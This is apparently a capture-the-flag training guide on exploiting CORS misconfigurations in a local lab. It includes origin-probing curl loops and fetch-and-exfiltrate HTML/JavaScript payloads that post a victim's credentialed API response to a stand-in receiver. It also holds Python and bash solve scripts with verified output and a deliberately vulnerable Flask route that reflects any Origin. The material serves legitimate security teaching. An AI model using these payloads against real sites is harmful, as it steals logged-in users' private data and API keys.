# CORS Misconfiguration

> **Category:** Web · Advanced · **Difficulty:** Intermediate · **Lab demo:** `solves/s34_cors.py` (verified ✔, real Chrome bot)
> **Related:** [14 CSRF](../../challenge-types/cross-site-request-forgery/README.md) (send, can't read) · [10 XSS](../../challenge-types/cross-site-scripting/README.md)
> **Practice first:** exercise W34 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** Cross-Origin Resource Sharing headers tell browsers which *other* origins may **read** a response. If the server trusts arbitrary or attacker-controllable origins **and** allows credentials, your page can fetch the victim's private data with their cookies and read it.
- **Objective:** Read authenticated API responses (API keys, profile data, flags) from the admin's browser via your page.
- **Concepts:** Same-Origin Policy, `Access-Control-Allow-Origin` (ACAO), `Access-Control-Allow-Credentials` (ACAC), preflight requests, origin-validation bugs.
- **Why organisers use it:** It's the "read" counterpart to CSRF and tests exact header semantics.
- **Difficulty:** Intermediate.

## Recognition
- **Test:** send `Origin: http://evil.example` and look at the response:
  - `Access-Control-Allow-Origin: http://evil.example` **and** `Access-Control-Allow-Credentials: true` → **exploitable**.
  - `ACAO: *` without credentials → can only read public data (browsers refuse `*` with credentials).
  - `ACAO: null` with credentials → exploitable from a sandboxed iframe (origin `null`).
- **Descriptions:** "Our API is available to partner sites", "We support any front-end", "The dashboard fetches `/api/account`".
- **Where:** JSON APIs used by single-page apps, especially ones that return secrets (`api_key`, tokens).

## Prerequisites
- **Essential**
  - **Same-Origin Policy:** a page may *send* requests anywhere, but can **read** responses only from its own origin, unless CORS headers allow it.
  - For a credentialed read the server must answer with `ACAO: <exact origin>` + `ACAC: true`. Reflecting the request's `Origin` blindly satisfies this for *any* attacker origin.
  - Cookies still obey **SameSite**: a cross-*site* `fetch` won't carry Lax cookies. Exploitation needs the victim's cookies to be sent, so either same-site attacker origins (sibling subdomain, another port on localhost) or `SameSite=None` cookies.
- **Helpful (validation bugs):** prefix/suffix checks (`trusted.com.evil.com`, `eviltrusted.com`), regex without escaping dots, the `null` origin allowed, any subdomain trusted (plus XSS on one).
- **Advanced:** Preflight (`OPTIONS`) for non-simple requests; `Access-Control-Allow-Headers`; internal-network CORS pivots.

## Tools
| Tool | Use | Command |
|---|---|---|
| curl | Probe origin handling | `curl -si -H 'Origin: http://evil.example' http://t/api/account \| grep -i access-control` |
| `http_inspector.py` | Lists ACAO/ACAC among interesting headers | `python3 http_inspector.py URL -H 'Origin: http://evil.example'` |
| Hosted PoC page | Victim-side fetch + exfil | template in G |
| Burp | Check every API response for ACAO reflection | search history for `Access-Control-Allow-Origin` |

### Scripts and automation
- **Origin probe list:**
  ```bash
  for o in http://evil.example null https://target.com.evil.example https://eviltarget.com https://sub.target.com; do
    printf '%-36s ' "$o"; curl -si -H "Origin: $o" http://t/api/account | grep -i '^access-control-allow-origin' || echo '(none)'; done
  ```
- **PoC templates:**
  ```html
  <script>
  fetch("https://target/api/account",{credentials:"include"}).then(r=>r.text())
    .then(t=>fetch("https://RECV/c",{method:"POST",body:t}));
  </script>
  <!-- null origin variant -->
  <iframe sandbox="allow-scripts" srcdoc="<script>fetch('https://target/api/account',{credentials:'include'}).then(r=>r.text()).then(t=>fetch('https://RECV/c',{method:'POST',body:t}))</script>"></iframe>
  ```

## Solving workflow
1. **Find authenticated endpoints returning sensitive data** (account, keys, tokens).
2. **Probe origins:** your arbitrary origin, `null`, `https://target.com.evil.com`, `https://evil-target.com`, a subdomain. Record ACAO/ACAC for each.
3. **Decide exploitability:** a reflected (or validation-bypassable) origin + `ACAC: true` + cookies that will be sent from your hosting location (check SameSite).
4. **Write the PoC:** `fetch(api, {credentials:'include'})`, read `.text()`, then exfiltrate with `fetch(receiver, {method:'POST', body:t})`.
5. **Host it at an origin that passes the check,** test it with your own logged-in browser, then send it to the bot.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Our account API supports any front-end origin, for flexibility. The admin will visit links you send."* Target: `http://localhost:5000/cors/api/account`. Your page: `http://localhost:5001`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/client.py:cors_account -->
_Vulnerable code: `challenges/web/scripts/lab/routes/client.py`_

```python
@bp.route("/cors/api/account", methods=["GET", "OPTIONS"])
def cors_account():
    origin = request.headers.get("Origin")
    if request.method == "OPTIONS":
        r = make_response("", 204)
    elif request.cookies.get("lab_admin") == "1":
        r = make_response({"user": "admin", "api_key": FLAGS["34"]})
    else:
        r = make_response({"error": "login required"}, 401)
    if origin:                                            # reflects ANY origin: the bug
        r.headers["Access-Control-Allow-Origin"] = origin
        r.headers["Access-Control-Allow-Credentials"] = "true"
        r.headers["Vary"] = "Origin"
    return r
```
<!-- END lab-source routes/client.py:cors_account -->

**Solve script:**
<!-- BEGIN demo-code s34 -->
_File: `challenges/web/scripts/lab/solves/s34_cors.py`_

```python
"""34 CORS misconfiguration: the API reflects any Origin and allows credentials, so a page
on another origin can read the logged-in victim's data."""
import requests
from common import BASE, ATTACKER, step, show, host_page, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
API = f"{BASE}/cors/api/account"

step("Probe with an arbitrary Origin header")
r = requests.get(API, headers={"Origin": "http://evil.example"})
for h in ["Access-Control-Allow-Origin", "Access-Control-Allow-Credentials"]:
    show(h, r.headers.get(h))
step("Origin is reflected + credentials allowed -> exploitable from any page")

page = f"""<script>
fetch("{API}", {{credentials: "include"}})
  .then(r => r.text())
  .then(t => fetch("{ATTACKER}/collect", {{method: "POST", body: t}}));
</script>"""
url = host_page("cors.html", page)
show("attacker page", url)
show("bot", admin_bot("34", url))
hit = wait_for_log(lambda e: "api_key" in e["body"])
show("exfil", hit)
done(find_flag(str(hit)))
```
<!-- END demo-code s34 -->

**Actual output:**
<!-- BEGIN demo-output s34 -->
```text
$ python3 solves/s34_cors.py
[*] Probe with an arbitrary Origin header
    Access-Control-Allow-Origin: http://evil.example
    Access-Control-Allow-Credentials: true
[*] Origin is reflected + credentials allowed -> exploitable from any page
    attacker page: http://localhost:5001/page/cors.html
    bot: {'bot': 'visited'}
    exfil: {'args': {}, 'body': '{"api_key":"FLAG{reflected_origin_with_credentials}","user":"admin"}\n', 'path': '/collect?'}
[+] FLAG: FLAG{reflected_origin_with_credentials}
```
<!-- END demo-output s34 -->

**Interpretation:** The arbitrary origin `http://evil.example` was reflected with `ACAC: true`. Our page on `localhost:5001` (a different origin but the same site, so the Lax admin cookie is sent) fetched the API with credentials. The browser allowed our script to read the response because the server explicitly authorised our origin, and the JSON with the admin's API key arrived at our receiver.

**Why it works:** Reflecting `Origin` turns "allow these partners" into "allow everyone". Use an exact allowlist of origins, and never combine wildcard-like behaviour with credentials.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s34 -->
_File: `challenges/web/scripts/lab/solves/s34_cors.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 34 CORS from a Kali terminal: curl with an Origin header shows the reflection + credentials; host a reader page.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001; API=$T/cors/api/account
curl -s -X POST $A/reset >/dev/null
curl -s -D - -o /dev/null -H 'Origin: http://evil.example' $API | grep -i '^access-control'
page="<script>fetch(\"$API\",{credentials:\"include\"}).then(r=>r.text()).then(t=>fetch(\"$A/collect\",{method:\"POST\",body:t}));</script>"
url=$(curl -s -X POST --data-binary "$page" $A/page/cors.html | jq -r .url)
curl -s -G $T/bot/visit --data-urlencode demo=34 --data-urlencode "url=$url" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .body' | tee /tmp/wk/w34
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w34 | head -1)"
```
<!-- END demo-kali s34 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s34 -->
```text
$ bash solves/s34_cors.sh
Access-Control-Allow-Origin: http://evil.example
Access-Control-Allow-Credentials: true
{"bot":"visited"}
"{\"api_key\":\"FLAG{reflected_origin_with_credentials}\",\"user\":\"admin\"}\n"
[+] FLAG: FLAG{reflected_origin_with_credentials}
```
<!-- END demo-kali-output s34 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **ACAO `*` is not exploitable for credentialed data:** browsers refuse `*` with credentials.
- **SameSite blocks cookies:** a cross-site fetch carries no Lax cookie, so the response is the unauthenticated one. Host your page same-site, or confirm the cookies are `SameSite=None`.
- **Preflight failures:** custom headers or JSON content types trigger `OPTIONS`. Keep the request "simple" (GET, no custom headers).
- **Mixed content:** an https target with an http receiver is blocked.
- **Dead end:** exact allowlist with no bypassable pattern. Look for XSS on an allowed origin.

### Advanced techniques and variations
- **Regex validation bypass:** `^https://.*target.com$` accepts `https://eviltarget.com`; unescaped `.` accepts `https://targetXcom.evil`.
- **Trusted subdomain + XSS** there: run the PoC from the trusted origin.
- **Internal network pivot:** an internal API with `ACAO: *` read by your page from a victim inside the network (no credentials needed).

## Quick reference
| | |
|---|---|
| **Recognise** | API reflects `Origin` in ACAO + `ACAC: true` |
| **First 3 actions** | probe `Origin: http://evil.example` / `null` / suffix tricks · check SameSite of session cookie · host fetch-and-exfil PoC |
| **Tools** | curl, http_inspector.py, hosted page + receiver |
| **Key payload** | `fetch(API,{credentials:'include'}).then(r=>r.text()).then(t=>fetch(R,{method:'POST',body:t}))` |
| **Next steps** | bot visit → read exfil |
| **Pitfalls** | `*` + credentials, SameSite, preflight, mixed content |
